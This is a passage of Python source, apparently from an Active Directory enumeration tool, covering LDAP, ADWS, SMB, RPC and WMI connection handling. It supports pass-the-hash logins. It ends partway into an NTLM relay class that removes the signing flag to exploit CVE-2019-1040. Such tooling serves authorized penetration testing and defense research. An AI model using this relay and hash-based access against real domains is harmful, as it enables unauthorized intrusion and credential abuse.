		connection.refresh_server_info()

		return channel_binding_value is not None

	def init_ldap_schannel_connection(self, target, tls):
		ldap_server_kwargs = {
			"connect_timeout": getattr(self.args, "ldap_timeout", 30),
			"host": target,
			"get_info": ldap3.DSA,
			"use_ssl": True if self.use_gc_ldaps or self.use_ldaps else False,
			"tls": tls,
			"port": self.port,
			"formatter": self._get_formatter()
		}

		proto, use_ssl, port = self._resolve_protocol(tls=self.use_ldaps or self.use_gc_ldaps)
		if proto:
			self.proto = proto
			ldap_server_kwargs["use_ssl"] = use_ssl
			ldap_server_kwargs["port"] = port

		ldap_server = ldap3.Server(**ldap_server_kwargs)

		ldap_connection_kwargs = {
			"receive_timeout": getattr(self.args, "ldap_timeout", 30),
			"server": ldap_server,
			"user": None,
			"raise_exceptions": True,
			"authentication": ldap3.SASL,
			"sasl_mechanism": ldap3.EXTERNAL
		}

		if self.ldap_user_dn:
			ldap_connection_kwargs["sasl_credentials"] = f"dn:{self.ldap_user_dn}"

		if ldap_server_kwargs.get("use_ssl"):
			ldap_connection_kwargs["auto_bind"] = ldap3.AUTO_BIND_NO_TLS
		else:
			ldap_connection_kwargs["auto_bind"] = ldap3.AUTO_BIND_TLS_BEFORE_BIND

		ldap_session = None
		try:
			logging.debug('Connecting to LDAP with parameters:')
			for k, v in ldap_connection_kwargs.items():
				logging.debug(f'  {k}: {v}')
			ldap_session = self._new_ldap3_connection(**ldap_connection_kwargs)
		except ldap3.core.exceptions.LDAPInvalidCredentialsResult as e:
			if ldap_session is not None:
				try:
					ldap_session.unbind()
				except Exception:
					pass
			if CHANNEL_BINDING_ERROR in str(e):
				message = "Server requires channel binding for this certificate bind"
			else:
				message = f"Schannel authentication failed: {str(e)}"
			raise ConnectionSetupError(message)
		except ldap3.core.exceptions.LDAPStrongerAuthRequiredResult as e:
			if ldap_session is not None:
				try:
					ldap_session.unbind()
				except Exception:
					pass
			raise ConnectionSetupError("LDAP signing is enforced by the server")
		except ldap3.core.exceptions.LDAPInappropriateAuthenticationResult as e:
			if ldap_session is not None:
				try:
					ldap_session.unbind()
				except Exception:
					pass
			raise ConnectionSetupError(f"Certificate bind refused by the server: {(e.message or e.description or '').rstrip(chr(0)).strip()}")
		except ldap3.core.exceptions.LDAPInvalidValueError as e:
			if ldap_session is not None:
				try:
					ldap_session.unbind()
				except Exception:
					pass
			logging.error(str(e))
			raise ConnectionSetupError(str(e))
		except Exception as e:
			if ldap_session is not None:
				try:
					ldap_session.unbind()
				except Exception:
					pass
			logging.error(f"Error during schannel authentication with error: {str(e)}")
			raise ConnectionSetupError(f"Schannel authentication failed: {str(e)}")

		if ldap_session.result is not None and ldap_session.result.get("result", 0) != 0:
			logging.error(f"AuthError: {ldap_session.result}")
			try:
				ldap_session.unbind()
			except Exception:
				pass
			raise ConnectionSetupError(f"Authentication error: {ldap_session.result}")

		self._ensure_schema_info(ldap_server, ldap_session)
		self._set_session_security_state(ldap_session)
		return ldap_server, ldap_session

	def init_adws_connection(self, target, domain=None, username=None, password=None, lmhash=None, nthash=None, aesKey='', kdcHost=None, use_kerberos=False, no_pass=False):
		self.proto = "ADWS"
		adws_mod = _lazy('adws')

		adws_server_kwargs = {
			"host": target,
			"port": getattr(self, "port", None) or 9389,
			"get_info": ldap3.DSA,
			"formatter": self._get_formatter()
		}
		adws_server = adws_mod.Server(**adws_server_kwargs)

		adws_connection_kwargs = {
			"user": username,
			"password": password,
			"domain": domain,
			"lmhash": lmhash,
			"nthash": nthash,
			"raise_exceptions": True,
			"aesKey": aesKey,
			"kdcHost": kdcHost,
			"use_kerberos": use_kerberos,
			"no_pass": no_pass,
			"receive_timeout": getattr(self.args, "ldap_timeout", 30),
			"connect_address": self._kerberos_transport_address(target) if use_kerberos else target,
		}
		try:
			adws_connection = adws_mod.Connection(adws_server, **adws_connection_kwargs)
			apply_obfuscation(adws_connection, self.obfuscation)
			# Pass cached TGT to avoid re-requesting from KDC
			if use_kerberos and self.TGT:
				adws_connection._cached_tgt = self.TGT
			adws_server, adws_session = adws_connection.connect(get_info=True)
			self._ensure_schema_info(adws_server, adws_session)
			# Cache TGT back for reuse by other protocols
			if use_kerberos and self.TGT is None and adws_connection._cached_tgt:
				self.TGT = adws_connection._cached_tgt
			return adws_server, adws_session
		except Exception as e:
			if self.args.stack_trace:
				raise e
			else:
				logging.error(f"Error during ADWS authentication with error: {str(e)}")
			raise ConnectionSetupError(f"ADWS authentication failed: {str(e)}")

	def init_ldap_connection(self, target, tls, domain=None, username=None, password=None, lmhash=None, nthash=None, sign_and_seal=None, channel_binding=None, auth_method=ldap3.NTLM, _retry_depth=0):
		if _retry_depth > 3:
			raise ConnectionSetupError("Maximum LDAP connection retry depth exceeded")
		ldap_server_kwargs = {
			"connect_timeout": getattr(self.args, "ldap_timeout", 30),
			"host": target,
			"get_info": ldap3.DSA,
			"allowed_referral_hosts": [('*', True)],
			"mode": ldap3.IP_V4_PREFERRED,
			"tls": tls,
			"formatter": self._get_formatter()
		}

		proto, use_ssl, port = self._resolve_protocol(tls)
		if proto:
			self.proto = proto
			ldap_server_kwargs["use_ssl"] = use_ssl
			ldap_server_kwargs["port"] = port

		bind = False

		ldap_server = ldap3.Server(**ldap_server_kwargs)
		
		user = None
		if auth_method == ldap3.NTLM:
			user = f'{domain}\\{username}'
		elif auth_method == ldap3.SIMPLE or auth_method == ldap3.SASL:
			user = f'{username}@{domain}'
		else:
			user = username

		ldap_connection_kwargs = {
			"receive_timeout": getattr(self.args, "ldap_timeout", 30),
			"user":user,
			"raise_exceptions": True,
			"authentication": auth_method
		}
		logging.debug(f"Authentication: {auth_method}, User: {user}")

		use_ssl = bool(ldap_server.ssl)
		security = self._security_kwargs(use_ssl, auth_method, sign_and_seal=sign_and_seal, channel_binding=channel_binding)
		ldap_connection_kwargs.update(security)
		if auth_method == ldap3.SIMPLE and not use_ssl:
			logging.warning("SIMPLE bind over plain LDAP sends the password in cleartext")
		retry_kwargs = dict(target=target, tls=tls, domain=domain, username=username, password=password, lmhash=lmhash, nthash=nthash, sign_and_seal=sign_and_seal, channel_binding=channel_binding, auth_method=auth_method, _retry_depth=_retry_depth + 1)
		
		logging.debug(f"Connecting to {ldap_server_kwargs['host']}, Port: {ldap_server_kwargs['port']}, SSL: {ldap_server_kwargs['use_ssl']}")
		if nthash:
			ldap_connection_kwargs["password"] = f'{lmhash}:{nthash}'
		elif password is not None:
			ldap_connection_kwargs["password"] = password
		
		ldap_session = None
		try:
			logging.debug('Connecting to LDAP with parameters:')
			for k, v in ldap_connection_kwargs.items():
				if k == "password":
					logging.debug(f'  {k}: **********')
				else:
					logging.debug(f'  {k}: {v}')
			ldap_session = self._new_ldap3_connection(ldap_server, **ldap_connection_kwargs)
			if auth_method == ldap3.NTLM:
				bind = self._ntlm_bind(ldap_session, domain, username, password, lmhash, nthash, security)
			else:
				bind = ldap_session.bind()
		except ldap3.core.exceptions.LDAPInvalidCredentialsResult as e:
			logging.debug("Server returns invalidCredentials")
			result_str = str(getattr(ldap_session, 'result', ''))
			if ldap_session is not None:
				try:
					ldap_session.unbind()
				except Exception:
					pass
			if CHANNEL_BINDING_ERROR in result_str:
				if "channel_binding" in security:
					logging.warning("Server rejected the channel binding token. Retrying without channel binding")
					retry_kwargs["channel_binding"] = False
					return self.init_ldap_connection(**retry_kwargs)
				if auth_method == ldap3.NTLM and use_ssl and not self.channel_binding_supported and password and not (lmhash or nthash):
					logging.warning("Channel binding is enforced but not supported by the installed ldap3. Falling back to SIMPLE authentication")
					retry_kwargs["auth_method"] = ldap3.SIMPLE
					return self.init_ldap_connection(**retry_kwargs)
				raise ConnectionSetupError(self._channel_binding_required_error())
		except ldap3.core.exceptions.LDAPStrongerAuthRequiredResult as e:
			if ldap_session is not None:
				try:
					ldap_session.unbind()
				except Exception:
					pass
			raise ConnectionSetupError(self._signing_required_error(auth_method))
		except (ldap3.core.exceptions.LDAPInappropriateAuthenticationResult, ldap3.core.exceptions.LDAPUnwillingToPerformResult) as e:
			if ldap_session is not None:
				try:
					ldap_session.unbind()
				except Exception:
					pass
			raise ConnectionSetupError(f"Bind refused by the server: {(e.message or e.description or '').rstrip(chr(0)).strip()}")
		except ldap3.core.exceptions.LDAPInvalidValueError as e:
			if ldap_session is not None:
				try:
					ldap_session.unbind()
				except Exception:
					pass
			logging.error(str(e))
			raise ConnectionSetupError(str(e))
		except ldap3.core.exceptions.LDAPOperationsErrorResult as e:
			if ldap_session is not None:
				try:
					ldap_session.unbind()
				except Exception:
					pass
			logging.error(f"Failed to bind with error: {str(e)}")
			raise ConnectionSetupError(f"Failed to bind: {str(e)}")

		if not bind:
			res = ldap_session.result or {}
			msg = res.get('message', '') or ''
			msg_parts = msg.split(',')
			error_code = msg_parts[2].replace("data", "").strip() if len(msg_parts) > 2 else ''
			error_status = LDAP.resolve_err_status(error_code) if error_code else None
			if error_code and error_status:
				logging.debug(f"{msg}")
			else:
				logging.error(f"Unexpected Error: {msg}")
			try:
				ldap_session.unbind()
			except Exception:
				pass

			raise ConnectionSetupError(f"Bind not successful: {res.get('description', 'unknown error')} [{error_status}]")
		else:
			logging.debug("Bind SUCCESS!")

		self._ensure_schema_info(ldap_server, ldap_session)
		self._set_session_security_state(ldap_session, channel_binding="channel_binding" in security)
		return ldap_server, ldap_session

	def _resolve_smb_credentials(self, username=None, password=None, nthash=None, lmhash=None, aesKey=None, domain=None, useCache=True):
		explicit_creds = any(v is not None for v in (username, password, nthash, lmhash, aesKey))
		if explicit_creds:
			eff_username = username or ''
			eff_password = password or ''
			eff_nthash = nthash or ''
			eff_lmhash = lmhash or ''
			eff_aesKey = aesKey or ''
			eff_domain = domain if domain is not None else (self._bind_domain() or '')
			use_kerberos = bool(eff_aesKey)
			eff_use_cache = False
		else:
			eff_username = getattr(self, 'username', None) or ''
			eff_password = getattr(self, 'password', None) or ''
			eff_nthash = getattr(self, 'nthash', None) or ''
			eff_lmhash = getattr(self, 'lmhash', None) or ''
			eff_aesKey = getattr(self, 'auth_aes_key', None) or ''
			eff_domain = domain if domain is not None else (self._bind_domain() or '')
			if eff_aesKey:
				use_kerberos = True
				eff_use_cache = False
			else:
				use_kerberos = bool(getattr(self, 'use_kerberos', False))
				eff_use_cache = useCache

		secret_material = f"{eff_password}\x00{eff_lmhash}\x00{eff_nthash}\x00{eff_aesKey}".encode('utf-8', errors='surrogatepass')
		cred_digest = hashlib.sha256(secret_material).hexdigest()[:16]
		auth_key = (eff_domain.lower(), eff_username.lower(), use_kerberos, cred_digest)
		return (
			eff_username, eff_password, eff_nthash, eff_lmhash, eff_aesKey,
			eff_domain, use_kerberos, eff_use_cache, explicit_creds, auth_key,
		)

	def init_smb_session(self, host, username=None, password=None, nthash=None, lmhash=None, aesKey=None, domain=None, timeout=10, useCache=True, force_new=False, show_exceptions=True):
		"""
		Initialize or retrieve an SMB session using the connection pool keyed by (host, credentials).
		"""
		(
			eff_username, eff_password, eff_nthash, eff_lmhash, eff_aesKey,
			eff_domain, use_kerberos, eff_use_cache, explicit_creds, auth_key,
		) = self._resolve_smb_credentials(username, password, nthash, lmhash, aesKey, domain, useCache)

		if getattr(self, '_smb_pool', None) is None:
			self._smb_pool = SMBConnectionPool(
				max_connections=20,
				cleanup_interval=0,
				keepalive_interval=0,
			)

		if force_new:
			self._smb_pool.remove_connection(host, auth_key=auth_key)
		
		def smb_connection_factory():
			return self._create_smb_connection(
				host,
				username=eff_username,
				password=eff_password,
				nthash=eff_nthash,
				lmhash=eff_lmhash,
				aesKey=eff_aesKey,
				domain=eff_domain,
				timeout=timeout,
				useCache=eff_use_cache,
				_use_kerberos=use_kerberos,
				_explicit_creds=explicit_creds,
			)
		
		try:
			return self._smb_pool.get_connection(host, smb_connection_factory, show_exceptions=show_exceptions, auth_key=auth_key)
		except Exception as e:
			if show_exceptions:
				logging.error(f"Failed to get SMB connection for host {host}: {str(e)}")
				raise

	def _create_smb_connection(self, host, username=None, password=None, nthash=None, lmhash=None, aesKey=None, domain=None, timeout=10, useCache=True, _use_kerberos=None, _explicit_creds=None):
		"""
		Create a new SMB connection with port 445 -> 139 fallback on connection refusal.
		"""
		if _use_kerberos is None or _explicit_creds is None:
			(
				username, password, nthash, lmhash, aesKey,
				domain, useKerberos, useCache, explicit_creds, _,
			) = self._resolve_smb_credentials(username, password, nthash, lmhash, aesKey, domain, useCache)
		else:
			useKerberos = _use_kerberos
			explicit_creds = _explicit_creds

		remote_host = host
		if useKerberos and not is_ipaddress(host):
			nameserver = getattr(self, 'nameserver', None)
			use_system_ns = getattr(self, 'use_system_ns', False)
			if nameserver or use_system_ns:
				resolved = host2ip(host, nameserver=nameserver, dns_timeout=min(timeout, 3), use_system_ns=use_system_ns, no_prompt=True)
				if resolved and is_ipaddress(resolved):
					remote_host = resolved

		ports = [445, 139]
		smb_cls = _lazy('SMBConnection')
		session_err_cls = _lazy('SessionError')
		
		for port in ports:
			conn = None
			try:
				logging.debug(f"[SMB] Attempting connection to {host} ({remote_host}):{port}")
				conn = smb_cls(host, remote_host, myName='localhost', sess_port=port, timeout=timeout)

				if useKerberos:
					self._handle_kerberos_smb_auth(
						conn, host, username, password, domain, lmhash, nthash, aesKey, useCache,
						explicit_creds=explicit_creds,
					)
				else:
					conn.login(username, password, domain, lmhash, nthash)

				logging.debug(f"[SMB] Successfully connected to {host}:{port}")
				return conn

			except ConnectionRefusedError as e:
				if conn:
					try: conn.close()
					except Exception: pass
				if port == 445 and 139 in ports:
					logging.debug(f"[SMB] Port 445 refused for {host}, trying 139: {str(e)}")
					continue
				raise
			except OSError as e:
				if conn:
					try: conn.close()
					except Exception: pass
				logging.debug(f"[SMB] Connection failed to {host}:{port}: {str(e)}")
				raise
			except (session_err_cls, AssertionError) as e:
				if conn:
					try: conn.close()
					except Exception: pass
				logging.debug(f"[SMB] Authentication failed to {host}:{port}: {str(e)}")
				raise
		
		raise ConnectionError(f"Failed to establish SMB connection to {host} on any port")

	def _handle_kerberos_smb_auth(self, conn, host, username, password, domain, lmhash, nthash, aesKey, useCache, explicit_creds=False):
		"""
		Handle Kerberos authentication for SMB connections
		"""
		smb_tgt = None if explicit_creds else getattr(self, 'TGT', None)
		smb_tgs = None

		if smb_tgt:
			useCache = False

		if useCache:
			from impacket.krb5.ccache import CCache

			try:
				ccache = CCache.loadFile(os.getenv('KRB5CCNAME'))
			except Exception as e:
				logging.debug(f'Could not load KRB5CCNAME: {str(e)}')
				ccache = None

			if ccache is not None:
				if not domain:
					domain = ccache.principal.realm['data'].decode('utf-8')
					logging.debug(f'Domain retrieved from CCache: {domain}')

				logging.debug(f'Using Kerberos Cache: {os.getenv("KRB5CCNAME")}')
				target_name = conn.getRemoteName() or host
				principal = f'cifs/{target_name.lower()}@{domain.upper()}'

				creds = ccache.getCredential(principal, anySPN=True)
				if creds is None:
					principal = f'krbtgt/{domain.upper()}@{domain.upper()}'
					creds = ccache.getCredential(principal, anySPN=False)
					if creds is not None:
						smb_tgt = creds.toTGT()
						if not explicit_creds:
							self.TGT = smb_tgt
						logging.debug('Using TGT from cache')
					else:
						logging.debug('No valid credentials found in cache')
				else:
					smb_tgs = creds.toTGS(principal)
					logging.debug('Using CIFS TGS from cache')

				if not username and creds is not None:
					username = creds['client'].prettyPrint().split(b'@')[0].decode('utf-8')
					logging.debug(f'Username retrieved from CCache: {username}')
				elif not username and len(ccache.principal.components) > 0:
					username = ccache.principal.components[0]['data'].decode('utf-8')
					logging.debug(f'Username retrieved from CCache: {username}')

		kdc_host = getattr(self, 'kdcHost', None) or getattr(self, 'dc_ip', None)
		conn.kerberosLogin(username, password, domain, lmhash, nthash, aesKey, kdc_host, smb_tgt, smb_tgs)

	@staticmethod
	def get_dynamic_endpoint(interface, target, port=135, timeout=10):
		if not isinstance(interface, bytes) and isinstance(interface, str):
			interface = _lazy('uuidtup_to_bin')((interface, "0.0"))

		string_binding = rf"ncacn_ip_tcp:{target}[{port}]"
		logging.debug(f"[Connections:get_dynamic_endpoint] Connecting to {string_binding}")
		rpctransport = _lazy('transport').DCERPCTransportFactory(string_binding)
		rpctransport.set_connect_timeout(timeout)
		dce = rpctransport.get_dce_rpc()
		dce.connect()
		logging.debug(f"[Connections:get_dynamic_endpoint] Connected to {string_binding}")
		try:
			return _lazy('epm').hept_map(target, interface, protocol="ncacn_ip_tcp", dce=dce)
		finally:
			try:
				dce.disconnect()
			except Exception:
				pass

	# stole from PetitPotam.py
	def connectRPCTransport(self,
		host=None,
		username=None,
		password=None,
		domain=None,
		lmhash=None,
		nthash=None,
		stringBindings=None,
		interface_uuid=None,
		port=None,
		auth=True,
		set_authn=False,
		authn_level=None,
		raise_exceptions=False,
		timeout=10,
	):
		if getattr(self, 'stack_trace', False):
			raise_exceptions = True

		if not host:
			host = self.dc_ip

		explicit_creds = any(v is not None for v in (username, password, lmhash, nthash))
		default_domain = self._bind_domain()

		if not domain:
			domain = default_domain

		if not username:
			username = self.username

		if username:
			if '/' in username or '\\' in username:
				domain, username = username.replace('/', '\\').split('\\', 1)
			elif '@' in username:
				username, domain = username.split('@', 1)

		domain_changed = bool(domain and default_domain and domain.casefold() != default_domain.casefold())
		if explicit_creds or domain_changed:
			password = password or ''
			nthash = nthash or ''
			lmhash = lmhash or ''
			aes_key = ''
			tgt = None
			use_kerberos = False
		else:
			password = self.password
			nthash = self.nthash
			lmhash = self.lmhash
			aes_key = self.auth_aes_key
			tgt = self.TGT
			use_kerberos = self.use_kerberos

		logging.debug(f"[RPCTransport] Using credentials: {username}, **********, {domain}, {lmhash}, {nthash}")

		if not stringBindings:
			stringBindings = self.get_dynamic_endpoint(_lazy('samr').MSRPC_UUID_SAMR, host, timeout=timeout)

		is_named_pipe = isinstance(stringBindings, str) and stringBindings.lower().startswith('ncacn_np:')
		last_pooled_smb = None

		def _build_and_connect(force_new_smb=False):
			nonlocal last_pooled_smb
			last_pooled_smb = None
			logging.debug(f"[RPCTransport] Connecting to {stringBindings}")
			rpctransport = _lazy('transport').DCERPCTransportFactory(stringBindings)
			if port is not None:
				rpctransport.set_dport(port)
			if hasattr(rpctransport, 'set_connect_timeout'):
				rpctransport.set_connect_timeout(timeout)

			pooled_smb = None
			smb_lock = None
			if (
				auth
				and is_named_pipe
				and hasattr(rpctransport, 'set_smb_connection')
				and getattr(self, '_smb_pool', None) is not None
				and (port is None or port == 445)
			):
				smb_kwargs = dict(timeout=timeout, force_new=force_new_smb, show_exceptions=False)
				if explicit_creds or domain_changed:
					smb_kwargs.update(
						username=username,
						password=password,
						domain=domain,
						lmhash=lmhash,
						nthash=nthash,
					)
				pooled_smb = self.init_smb_session(host, **smb_kwargs)
				last_pooled_smb = pooled_smb
				if pooled_smb is not None:
					rpctransport.set_smb_connection(pooled_smb)
					raw_lock = vars(pooled_smb).get('_smb_lock') if hasattr(pooled_smb, '__dict__') else None
					if raw_lock is not None and hasattr(raw_lock, '__enter__'):
						smb_lock = raw_lock
						for _method_name in ('connect', 'send', 'recv', 'disconnect'):
							_orig = getattr(rpctransport, _method_name, None)
							if callable(_orig):
								def _make_locked(fn, lock):
									def _locked(*args, **kwargs):
										with lock:
											return fn(*args, **kwargs)
									return _locked
								setattr(rpctransport, _method_name, _make_locked(_orig, smb_lock))

			if pooled_smb is None:
				if hasattr(rpctransport, 'set_credentials') and auth:
					rpctransport.set_credentials(username, password, domain, lmhash, nthash, aesKey=aes_key, TGT=tgt)
				if hasattr(rpctransport, 'set_kerberos') and use_kerberos and auth:
					rpctransport.set_kerberos(use_kerberos, kdcHost=self.kdcHost)
				if host:
					remote_host = host
					if use_kerberos and not is_ipaddress(host):
						nameserver = getattr(self, 'nameserver', None)
						use_system_ns = getattr(self, 'use_system_ns', False)
						if nameserver or use_system_ns:
							resolved = host2ip(host, nameserver=nameserver, dns_timeout=min(timeout, 3), use_system_ns=use_system_ns, no_prompt=True)
							if resolved and is_ipaddress(resolved):
								remote_host = resolved
						if hasattr(rpctransport, 'setRemoteName'):
							rpctransport.setRemoteName(host)
					rpctransport.setRemoteHost(remote_host)
					if (
						use_kerberos
						and is_ipaddress(host)
						and host == getattr(self, 'dc_ip', None)
						and self.kdcHost
						and is_valid_fqdn(self.kdcHost)
					):
						rpctransport.setRemoteName(self.kdcHost)

			dce = rpctransport.get_dce_rpc()
			if auth:
				if use_kerberos:
					dce.set_auth_type(_lazy('RPC_C_AUTHN_GSS_NEGOTIATE'))
				if authn_level is not None:
					dce.set_auth_level(authn_level)
				elif set_authn:
					if not use_kerberos:
						dce.set_auth_type(_lazy('RPC_C_AUTHN_WINNT'))
					dce.set_auth_level(_lazy('RPC_C_AUTHN_LEVEL_PKT_PRIVACY'))
			elif authn_level is not None:
				dce.set_auth_level(authn_level)

			try:
				dce.connect()
				if interface_uuid:
					dce.bind(interface_uuid)
			except Exception:
				try:
					dce.disconnect()
				except Exception:
					pass
				raise
			return dce

		dce = None
		try:
			dce = _build_and_connect(force_new_smb=False)
			return dce
		except OSError as e:
			# Retry once with a fresh SMB session if a reused pooled socket went stale
			if last_pooled_smb is not None and getattr(self, '_smb_pool', None) is not None:
				self._smb_pool.invalidate_connection(last_pooled_smb)
				try:
					dce = _build_and_connect(force_new_smb=True)
					return dce
				except Exception as retry_err:
					e = retry_err
			logging.debug(f"[RPCTransport:OSError] {str(e)}")
			if raise_exceptions:
				raise e
			return None
		except _lazy('SessionError') as e:
			logging.debug(f"[RPCTransport:SessionError] {str(e)}")
			if raise_exceptions:
				raise e
			return None
		except Exception as e:
			logging.debug(f"[RPCTransport:Exception] {str(e)}")
			if raise_exceptions:
				raise e
			return None

	def connectEVEN6(self, host, username=None, password=None, domain=None, lmhash=None, nthash=None):
		"""Connect to EVEN6 RPC endpoint and return an EventLogQuery instance.

		Tries TCP via EPM first (required for Server 2025), falls back to named pipe.
		"""
		from powerview.modules.eventlog import EventLogQuery

		eq = EventLogQuery(self)
		if eq.connect_even6(host, username=username, password=password, domain=domain, lmhash=lmhash, nthash=nthash):
			return eq
		return None

	def init_wmi_session(self, target, username=None, password=None, domain=None, lmhash=None, nthash=None, aesKey=None, do_kerberos=None, namespace='//./root/cimv2'):
		use_kerberos = do_kerberos if do_kerberos is not None else getattr(self, 'use_kerberos', False)
		explicit_creds = any(v is not None for v in (username, password, lmhash, nthash, aesKey))
		eff_domain = domain if domain is not None else self._bind_domain()
		dcom_cls = _lazy('DCOMConnection')
		wmi_mod = _lazy('wmi')
		null_val = _lazy('NULL')
		dcerpc_err_cls = _lazy('DCERPCSessionError')
		dcom = dcom_cls(
				target,
				username if username is not None else self.username,
				password if password is not None else ('' if explicit_creds else self.password),
				eff_domain,
				lmhash if lmhash is not None else ('' if explicit_creds else self.lmhash),
				nthash if nthash is not None else ('' if explicit_creds else self.nthash),
				aesKey if aesKey is not None else ('' if explicit_creds else getattr(self, 'auth_aes_key', None)),
				TGT=None if explicit_creds else getattr(self, 'TGT', None),
				oxidResolver=True,
				doKerberos=use_kerberos,
				kdcHost=getattr(self, 'kdcHost', None) if use_kerberos else None
			)
		wmi_conn = None
		try:
			iInterface = dcom.CoCreateInstanceEx(wmi_mod.CLSID_WbemLevel1Login, wmi_mod.IID_IWbemLevel1Login)
			iWbemLevel1Login = wmi_mod.IWbemLevel1Login(iInterface)
			wmi_conn = iWbemLevel1Login.NTLMLogin(namespace, null_val, null_val)
			iWbemLevel1Login.RemRelease()
			wmi_lock = getattr(self, '_wmi_lock', None)
			if wmi_lock is not None:
				with wmi_lock:
					self._wmi_sessions.append((dcom, wmi_conn))
					self.dcom = dcom
					self.wmi_conn = wmi_conn
			else:
				self.dcom = dcom
				self.wmi_conn = wmi_conn
			return dcom, wmi_conn
		except dcerpc_err_cls as e:
			if hasattr(e, 'error_code') and e.error_code == 0x80041003:
				logging.debug(f"[init_wmi_session] Access denied (0x80041003): {e}")
				self._close_wmi_pair(dcom, wmi_conn)
				return None, None
			self._close_wmi_pair(dcom, wmi_conn)
			raise
		except Exception as e:
			if 'WBEM_E_ACCESS_DENIED' in str(e) or '0x80041003' in str(e):
				logging.debug(f"[init_wmi_session] Access denied: {e}")
				self._close_wmi_pair(dcom, wmi_conn)
				return None, None
			self._close_wmi_pair(dcom, wmi_conn)
			raise

	@staticmethod
	def _close_wmi_pair(dcom, wmi_conn):
		if wmi_conn is not None:
			try:
				wmi_conn.RemRelease()
			except Exception as e:
				logging.debug(f"[disconnect_wmi_session] RemRelease failed: {e}")
		if dcom is not None:
			try:
				dcom.disconnect()
			except Exception as e:
				logging.debug(f"[disconnect_wmi_session] dcom.disconnect failed: {e}")

	def disconnect_wmi_session(self, dcom=None, wmi_conn=None):
		try:
			wmi_lock = getattr(self, '_wmi_lock', None)
			if dcom is not None or wmi_conn is not None:
				if wmi_lock is not None:
					with wmi_lock:
						self._wmi_sessions = [
							pair for pair in getattr(self, '_wmi_sessions', [])
							if pair[0] is not dcom and pair[1] is not wmi_conn
						]
						if self.dcom is dcom:
							self.dcom = None
						if self.wmi_conn is wmi_conn:
							self.wmi_conn = None
				self._close_wmi_pair(dcom, wmi_conn)
				return

			pairs = []
			if wmi_lock is not None:
				with wmi_lock:
					pairs = list(getattr(self, '_wmi_sessions', []))
					self._wmi_sessions = []
					if self.dcom or self.wmi_conn:
						if not any(p[0] is self.dcom and p[1] is self.wmi_conn for p in pairs):
							pairs.append((self.dcom, self.wmi_conn))
					self.dcom = None
					self.wmi_conn = None
			else:
				if getattr(self, 'dcom', None) or getattr(self, 'wmi_conn', None):
					pairs.append((getattr(self, 'dcom', None), getattr(self, 'wmi_conn', None)))
				self.dcom = None
				self.wmi_conn = None

			for pair_dcom, pair_wmi in pairs:
				self._close_wmi_pair(pair_dcom, pair_wmi)
		except Exception as e:
			logging.debug(f"[disconnect_wmi_session] Unexpected error: {e}")

	@session_locked
	def is_connection_alive(self):
		"""
		Check if the LDAP connection is alive and functional
		
		Returns:
			bool: True if connection is alive, False otherwise
		"""
		lock = session_lock(self)
		if lock.interrupted and not lock.recovering:
			return False
		try:
			if not self.ldap_session or not hasattr(self.ldap_session, 'bound') or not self.ldap_session.bound:
				return False
			
			if hasattr(self.ldap_session, 'is_connection_alive'):
				return self.ldap_session.is_connection_alive()
			
			try:
				result = self.ldap_session.search(
					search_base=self.ldap_server.info.other['defaultNamingContext'][0],
					search_filter='(objectClass=*)',
					search_scope='BASE',
					attributes=['1.1']
				)
				return result
			except (KeyError, AttributeError, IndexError):
				try:
					result = self.ldap_session.search(
						search_base='',
						search_filter='(objectClass=*)',
						search_scope='BASE',
						attributes=['namingContexts']
					)
					return result
				except Exception:
					return False
		except (ldap3.core.exceptions.LDAPSocketOpenError, 
				ldap3.core.exceptions.LDAPSessionTerminatedByServerError,
				ldap3.core.exceptions.LDAPSocketSendError,
				ldap3.core.exceptions.LDAPSocketReceiveError):
			return False
		except Exception:
			return False

	@session_locked
	def keep_alive(self):
		"""
		Perform a lightweight LDAP operation to keep the connection alive
		
		Returns:
			bool: True if connection is still alive, False otherwise
		"""
		try:
			session = self.ldap_session
			if isinstance(session, ldap3.Connection):
				if not getattr(session, 'bound', False) or getattr(session, 'closed', False):
					return False
				logging.debug("[Connection] Sending RootDSE currentTime keep-alive probe")
				sock = getattr(session, 'socket', None)
				old_timeout = None
				timeout_changed = False
				if sock is not None and hasattr(sock, 'gettimeout') and hasattr(sock, 'settimeout'):
					try:
						old_timeout = sock.gettimeout()
						probe_timeout = min(old_timeout, 5) if old_timeout is not None else 5
						sock.settimeout(probe_timeout)
						timeout_changed = True
					except OSError:
						timeout_changed = False
				try:
					return bool(session.search(
						search_base='',
						search_filter='(objectClass=*)',
						search_scope=ldap3.BASE,
						attributes=['currentTime']
					))
				finally:
					if timeout_changed and getattr(session, 'socket', None) is sock:
						try:
							sock.settimeout(old_timeout)
						except OSError:
							pass
			elif hasattr(session, 'keep_alive'):
				return bool(session.keep_alive())
			else:
				logging.debug("[Connection] Using is_connection_alive() to keep connection alive")
				return self.is_connection_alive()
		except Exception as e:
			logging.debug(f"[Connection] Connection keep-alive check failed: {str(e)}")
			return False

	def __del__(self):
		"""Destructor to ensure all resources are properly cleaned up"""
		try:
			self.close()
		except Exception:
			pass

	def get_smb_session_stats(self):
		"""
		Get SMB connection pool statistics
		
		Returns:
			dict: Statistics about SMB connections
		"""
		if getattr(self, '_smb_pool', None) is None:
			return {
				'protocol': 'SMB',
				'status': 'not_initialized',
				'total_connections': 0,
				'max_connections': 0,
				'failed_attempts': 0,
				'hosts': {},
			}
		return self._smb_pool.get_pool_stats()

	def remove_smb_connection(self, host):
		"""
		Remove SMB connection for specific host
		
		Args:
			host: Target host name or IP
		"""
		if getattr(self, '_smb_pool', None) is not None:
			self._smb_pool.remove_connection(host)

class LDAPRelayServer(LDAPRelayClient):
	def initConnection(self):
		self.ldap_relay.scheme = "LDAP"
		self.server = ldap3.Server(f"ldap://{self.targetHost}:{self.targetPort}", get_info=ldap3.ALL)
		self.session = ldap3.Connection(self.server, user="a", password="b", authentication=ldap3.NTLM)
		self.session.open(False)
		return True

	def sendAuth(self, authenticateMessageBlob, serverChallenge=None):
		if unpack('B', authenticateMessageBlob[:1])[0] == SPNEGO_NegTokenResp.SPNEGO_NEG_TOKEN_RESP:
			respToken2 = SPNEGO_NegTokenResp(authenticateMessageBlob)
			token = respToken2['ResponseToken']
		else:
			token = authenticateMessageBlob

		authMessage = NTLMAuthChallengeResponse()
		authMessage.fromString(token)
		# When exploiting CVE-2019-1040, remove flags
		if self.serverConfig.remove_mic:
			if authMessage['flags'] & NTLMSSP_NEGOTIATE_SIGN == NTLMSSP_NEGOTIATE_SIGN:
				authMessage['flags'] ^= NTLMSSP_NEGOTIATE_SIGN
